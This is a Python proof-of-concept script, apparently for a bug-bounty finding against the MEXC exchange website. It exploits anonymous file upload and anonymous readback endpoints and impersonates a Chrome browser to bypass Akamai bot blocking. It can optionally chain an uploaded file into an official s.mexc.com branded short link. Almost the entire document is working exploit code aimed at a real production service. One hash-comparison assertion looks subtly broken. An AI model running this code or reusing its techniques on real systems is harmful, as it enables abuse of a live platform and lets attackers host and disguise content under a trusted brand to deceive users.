#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
MEXC www.mexc.com 匿名图片上传 + 匿名回读 (+ 可选品牌短链串联)

finding: task#33 / finding_id=508  (verified)
前置: curl_cffi (impersonate=chrome131) —— 裸 requests/curl 会被 Akamai 403
用法:
    python3 mexc_api_file_upload_anon.py
    python3 mexc_api_file_upload_anon.py --shortlink   # 额外铸造 s.mexc.com 短链
注意: 仅用于授权测试; 上传内容请保持无害且体积小; 上传物为公开可读, 勿放敏感数据。
"""
import argparse
import base64
import hashlib

from curl_cffi import requests as cffi_requests

BASE = "https://www.mexc.com"
MIRROR = "https://www.mexc.co"          # 主域被 Akamai 拦时同后端镜像
AFFILIATES = "https://affiliates.mexc.com"

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

# 67 字节 2x2 PNG，可直接用作最小验证载荷
PNG_2X2 = base64.b64decode(
    "iVBORw0KGgoAAAANSUhEUgAAAAIAAAACCAYAAABytg0kAAAAGElEQVR4nGNgYPgPBA"
    "YGBjYGBgYGBgYGBgYAAwAANwAB0kFF6QAAAABJRU5ErkJggg=="
)


def new_session():
    s = cffi_requests.Session(impersonate="chrome131")
    s.headers.update({"User-Agent": UA, "Accept": "application/json, text/plain, */*",
                      "Origin": BASE, "Referer": BASE + "/"})
    return s


def upload(s, base, data, filename, filetype=0):
    """POST /api/file/upload —— 零凭据图片上传，返回 F 开头 fileId"""
    body = {
        "content": base64.b64encode(data).decode(),
        "fileName": filename,
        "fileType": filetype,
    }
    r = s.post(base + "/api/file/upload", json=body, timeout=30)
    print("[upload] %s -> %s %s" % (base + "/api/file/upload", r.status_code, r.text[:300]))
    j = r.json()
    if j.get("code") != 0:
        raise SystemExit("upload failed, code=%r msg=%r" % (j.get("code"), j.get("msg")))
    return j["data"]


def upload_alias(s, base, data, filename, filetype=7):
    """别名 /api/platform/file/upload（同一后端）"""
    body = {
        "content": base64.b64encode(data).decode(),
        "fileName": filename,
        "fileType": filetype,
    }
    r = s.post(base + "/api/platform/file/upload", json=body, timeout=30)
    print("[upload-alias] -> %s %s" % (r.status_code, r.text[:300]))
    return r.json().get("data")


def download(file_id, base=BASE):
    """GET /api/file/download/{id} —— 全新无 Cookie 会话匿名直读"""
    s2 = new_session()          # 刻意新建会话，证明与上传者无任何绑定
    url = "%s/api/file/download/%s" % (base, file_id)
    r = s2.get(url, timeout=60)
    body = r.content
    print("[download] GET %s -> %s ct=%r len=%d md5=%s cd=%r" % (
        url, r.status_code, r.headers.get("Content-Type"), len(body),
        hashlib.md5(body).hexdigest(), r.headers.get("Content-Disposition")))
    return r, body


def negative_controls():
    """对照：排除「全站无鉴权 / SPA 兜底」"""
    s = new_session()
    for path in ("/api/platform/spot/operate/web/trace/upload", "/api/__no_such_path__"):
        r = s.get(BASE + path, timeout=20) if "no_such" in path else s.post(BASE + path, json={}, timeout=20)
        print("[control] %s -> %s %s" % (path, r.status_code, r.text[:160]))


def shortlink(file_id):
    """串联: 把官方下载 URL 铸成 s.mexc.com 品牌短链（host 可控）"""
    s = new_session()
    body = {"host": "%s/api/file/download/%s#" % (BASE, file_id), "type": "3"}
    r = s.post(AFFILIATES + "/api/agent/main/shortUrl/generate", json=body, timeout=30)
    print("[shortlink] -> %s %s" % (r.status_code, r.text[:400]))
    j = r.json()
    data = j.get("data")
    if isinstance(data, dict):
        data = data.get("shortUrl") or data.get("url")
    return data


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default=BASE, help="目标基址, Akamai 拦主域时用 https://www.mexc.co")
    ap.add_argument("--shortlink", action="store_true", help="额外铸造 s.mexc.com 品牌短链")
    args = ap.parse_args()

    s = new_session()
    file_id = upload(s, args.base, PNG_2X2, "artex_probe.png", filetype=0)
    print("[*] fileId =", file_id)

    r, body = download(file_id, args.base)
    assert r.status_code == 200, "download not 200"
    assert hashlib.md5(body) == hashlib.md5(PNG_2X2), "content mismatch"
    assert not r.headers.get("Content-Disposition"), "unexpected Content-Disposition"
    print("[+] 成立: 匿名上传 -> 匿名回读, md5 一致, 无 Content-Disposition")

    alias_id = upload_alias(s, args.base, PNG_2X2, "artex_probe.png", filetype=7)
    if alias_id:
        download(alias_id, args.base)
        print("[+] 别名 /api/platform/file/upload 同样匿名可用")

    negative_controls()

    if args.shortlink:
        u = shortlink(file_id)
        print("[+] 品牌短链:", u)


if __name__ == "__main__":
    main()